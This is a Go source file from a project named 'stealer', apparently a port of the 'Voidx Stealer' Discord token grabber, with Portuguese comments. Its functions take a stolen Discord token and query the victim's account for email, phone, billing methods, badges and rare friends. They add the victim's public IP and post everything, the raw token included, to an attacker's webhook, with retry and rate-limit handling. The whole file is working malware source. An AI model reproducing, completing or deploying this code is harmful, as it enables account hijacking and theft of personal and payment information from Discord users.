package discord

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"strconv"
	"strings"
	"time"

	"stealer/internal/obf"
	"stealer/internal/system"
)

// Constantes copiadas literalmente do voidx.py (upl05dT4k31/upload).
const (
	userAgent  = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0"
	footerText = "Voidx Stealer"
	embedColor = 2895667
)

var (
	noAvatar = obf.NoAvatar
)

// TokenInfo espelha o retorno de G3tT0k4n1nf9 (enriquecido em Report).
type TokenInfo struct {
	Username      string
	Discriminator string
	Email         string
	ID            string
	Avatar        string
	Phone         string
	Flags         int
	Nitro         int // premium_type do Discord API
	Billing       string
	Badges        string
	Friends       string
}

type badge struct {
	name  string
	value int
	emoji string
}

// b4dg3List replica a tabela literal de G3tB4dg31/G3tUHQFr13ndS do voidx.py.
// Retorna um literal novo (sem estado global mutável).
func b4dg3List() []badge {
	return []badge{
		{"Early_Verified_Bot_Developer", 131072, "<:developer:874750808472825986> "},
		{"Bug_Hunter_Level_2", 16384, "<:bughunter_2:874750808430874664> "},
		{"Early_Supporter", 512, "<:early_supporter:874750808414113823> "},
		{"House_Balance", 256, "<:balance:874750808267292683> "},
		{"House_Brilliance", 128, "<:brilliance:874750808338608199> "},
		{"House_Bravery", 64, "<:bravery:874750808388952075> "},
		{"Bug_Hunter_Level_1", 8, "<:bughunter_1:874750808426692658> "},
		{"HypeSquad_Events", 4, "<:hypesquad_events:874750808594477056> "},
		{"Partnered_Server_Owner", 2, "<:partner:874750808678354964> "},
		{"Discord_Employee", 1, "<:staff:874750808728666152> "},
	}
}

// FetchBadges replica G3tB4dg31(flags).
func FetchBadges(flags int) string {
	if flags == 0 {
		return ""
	}
	var out string
	for _, b := range b4dg3List() {
		if flags/b.value != 0 {
			out += b.emoji
			flags = flags % b.value
		}
	}
	return out
}

// FetchTokenInfo replica G3tT0k4n1nf9: GET discordapp.com/api/v6/users/@me.
func FetchTokenInfo(ctx context.Context, tok string) (TokenInfo, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, obf.DiscordAPIMe, nil)
	if err != nil {
		return TokenInfo{}, err
	}
	setHeaders(req, tok)

	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		return TokenInfo{}, err
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return TokenInfo{}, err
	}

	var u struct {
		Username      string `json:"username"`
		Discriminator string `json:"discriminator"`
		Email         string `json:"email"`
		ID            string `json:"id"`
		Avatar        string `json:"avatar"`
		PublicFlags   int    `json:"public_flags"`
		PremiumType   int    `json:"premium_type"`
		Phone         string `json:"ph0n3"` // chave literal do voidx.py (não é "phone")
	}
	if err := json.Unmarshal(body, &u); err != nil {
		return TokenInfo{}, err
	}

	return TokenInfo{
		Username:      u.Username,
		Discriminator: u.Discriminator,
		Email:         u.Email,
		ID:            u.ID,
		Avatar:        u.Avatar,
		Phone:         u.Phone,
		Flags:         u.PublicFlags,
		Nitro:         u.PremiumType,
	}, nil
}

// FetchBilling replica G3tb1ll1ng. Retorna "" em erro (era False no Python) e
// "```None```" quando a lista de métodos é vazia.
func FetchBilling(ctx context.Context, tok string) string {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, obf.DiscordBilling, nil)
	if err != nil {
		return ""
	}
	setHeaders(req, tok)

	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		return ""
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return ""
	}

	var methods []struct {
		Invalid bool `json:"invalid"`
		Type    int  `json:"type"`
	}
	if err := json.Unmarshal(body, &methods); err != nil {
		return ""
	}
	if len(methods) == 0 {
		return "```None```"
	}

	var out string
	for _, m := range methods {
		if !m.Invalid {
			switch m.Type {
			case 1:
				out += ":credit_card:"
			case 2:
				out += ":parking: "
			}
		}
	}
	return out
}

// FetchHQFriends replica G3tUHQFr13ndS:
// GET discord.com/api/v6/users/@me/relationships. Retorna "" em erro.
func FetchHQFriends(ctx context.Context, tok string) string {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, obf.DiscordRelationships, nil)
	if err != nil {
		return ""
	}
	setHeaders(req, tok)

	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		return ""
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return ""
	}

	var friends []struct {
		Type int `json:"type"`
		User struct {
			PublicFlags   int    `json:"public_flags"`
			Username      string `json:"username"`
			Discriminator string `json:"discriminator"`
			ID            string `json:"id"`
		} `json:"user"`
	}
	if err := json.Unmarshal(body, &friends); err != nil {
		return ""
	}

	var uhq string
	for _, f := range friends {
		flags := f.User.PublicFlags
		var owned string
		for _, b := range b4dg3List() {
			if flags/b.value != 0 && f.Type == 1 {
				if !strings.Contains(b.name, "House") {
					owned += b.emoji
				}
				flags = flags % b.value
			}
		}
		if owned != "" {
			uhq += fmt.Sprintf("%s | %s#%s (%s)\n", owned, f.User.Username, f.User.Discriminator, f.User.ID)
		}
	}
	return uhq
}

// Report replica upl05dT4k31(t0k3n, path): monta o embed completo e o envia
// ao webhook. globalInfo é passado pelo chamador (equivale a globalInfo()).
func Report(ctx context.Context, tok, path, webhook, globalInfo string) error {
	info, err := FetchTokenInfo(ctx, tok)
	if err != nil {
		return err
	}

	pfp := noAvatar
	if info.Avatar != "" {
		pfp = fmt.Sprintf(obf.DiscordAvatar, info.ID, info.Avatar)
	}

	billing := FetchBilling(ctx, tok)
	badges := FetchBadges(info.Flags)
	friends := FetchHQFriends(ctx, tok)
	if friends == "" {
		friends = "```No Rare Friends```"
	}

	phone := info.Phone
	var nitro string
	switch info.Nitro {
	case 1:
		nitro = "<a:DE_BadgeNitro:865242433692762122>"
	case 2:
		nitro = "<a:DE_BadgeNitro:865242433692762122><a:autr_boost1:1038724321771786240>"
	}
	if billing == "" {
		badges, phone, billing = "🔒", "🔒", "🔒"
	}
	if nitro == "" && badges == "" {
		nitro = "```None```"
	}

	ip, err := system.FetchPublicIP(ctx)
	if err != nil {
		ip = "None" // g3t1p() do Python retorna "None" em falha
	}

	payload := map[string]any{
		"content": fmt.Sprintf("%s | `%s`", globalInfo, path),
		"embeds": []any{
			map[string]any{
				"color": embedColor,
				"fields": []any{
					field("<a:hyperNOPPERS:828369518199308388> Token:", fmt.Sprintf("```%s```", tok), true),
					field("<:mail:750393870507966486> Email:", fmt.Sprintf("```%s```", info.Email), true),
					field("<a:1689_Ringing_Phone:755219417075417088> Phone:", fmt.Sprintf("```%s```", phone), true),
					field("<:mc_earth:589630396476555264> IP:", fmt.Sprintf("```%s```", ip), true),
					field("<:woozyface:874220843528486923> Badges:", nitro+badges, true),
					field("<a:4394_cc_creditcard_cartao_f4bihy:755218296801984553> Billing:", billing, true),
					field("<a:mavikirmizi:853238372591599617> HQ Friends:", friends, false),
				},
				"author": map[string]any{
					"name":     fmt.Sprintf("%s#%s (%s)", info.Username, info.Discriminator, info.ID),
					"icon_url": pfp,
				},
				"footer":    map[string]any{"text": footerText},
				"thumbnail": map[string]any{"url": pfp},
			},
		},
		"attachments": []any{},
	}
	// allowed_mentions: sem isto o Discord pode filtrar @everyone conforme a
	// config do canal. Não há "@everyone" no content de Report (Fix 4), então
	// este report nunca pinga de fato.
	payload["allowed_mentions"] = map[string]any{"parse": []string{"everyone"}}

	return postWebhook(ctx, webhook, payload)
}

func field(name, value string, inline bool) map[string]any {
	return map[string]any{"name": name, "value": value, "inline": inline}
}

func setHeaders(req *http.Request, tok string) {
	req.Header.Set("Authorization", tok)
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("User-Agent", userAgent)
}

// postWebhook replica L04durl1b: até 8 tentativas imediatas, sem backoff.
func postWebhook(ctx context.Context, hook string, payload any) error {
	body, err := json.Marshal(payload)
	if err != nil {
		return err
	}

	var last error
	for range 8 {
		if err := ctx.Err(); err != nil {
			return err
		}
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, hook, bytes.NewReader(body))
		if err != nil {
			return err
		}
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("User-Agent", userAgent)

		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			last = err
			continue
		}
		if resp.StatusCode == http.StatusTooManyRequests {
			// 429: lê Retry-After/body, drena, dorme e retenta.
			wait := parseRetryAfter(resp)
			_, _ = io.Copy(io.Discard, resp.Body)
			resp.Body.Close()
			if wait > 0 {
				select {
				case <-ctx.Done():
					return ctx.Err()
				case <-time.After(wait):
				}
			}
			last = errors.New("webhook: 429 rate limited")
			continue
		}
		if resp.StatusCode >= 400 && resp.StatusCode < 500 {
			// outro 4xx: payload inválido, webhook deletado, etc. Não retenta.
			_, _ = io.Copy(io.Discard, resp.Body)
			resp.Body.Close()
			return fmt.Errorf("webhook: status %d (no retry)", resp.StatusCode)
		}
		_, _ = io.Copy(io.Discard, resp.Body)
		resp.Body.Close()
		if resp.StatusCode/100 == 2 {
			return nil
		}
		last = fmt.Errorf("webhook: status %d", resp.StatusCode)
	}
	if last == nil {
		last = errors.New("webhook: all attempts failed")
	}
	return last
}

// parseRetryAfter extrai o tempo de espera de um 429: header Retry-After
// (segundos, int ou float) ou, na ausência, o body JSON {"retry_after": X.X}.
// Default 5s; cap de 30s (não dorme mais que isso mesmo se o Discord pedir).
func parseRetryAfter(resp *http.Response) time.Duration {
	const (
		fallback = 5 * time.Second
		maxWait  = 30 * time.Second
	)

	var d time.Duration
	if h := resp.Header.Get("Retry-After"); h != "" {
		if f, err := strconv.ParseFloat(strings.TrimSpace(h), 64); err == nil {
			d = time.Duration(f * float64(time.Second))
		}
	} else {
		body, _ := io.ReadAll(io.LimitReader(resp.Body, 1024))
		var p struct {
			RetryAfter float64 `json:"retry_after"`
		}
		if err := json.Unmarshal(bytes.TrimSpace(body), &p); err == nil && p.RetryAfter > 0 {
			d = time.Duration(p.RetryAfter * float64(time.Second))
		}
	}
	if d <= 0 {
		d = fallback
	}
	if d > maxWait {
		d = maxWait
	}
	return d
}
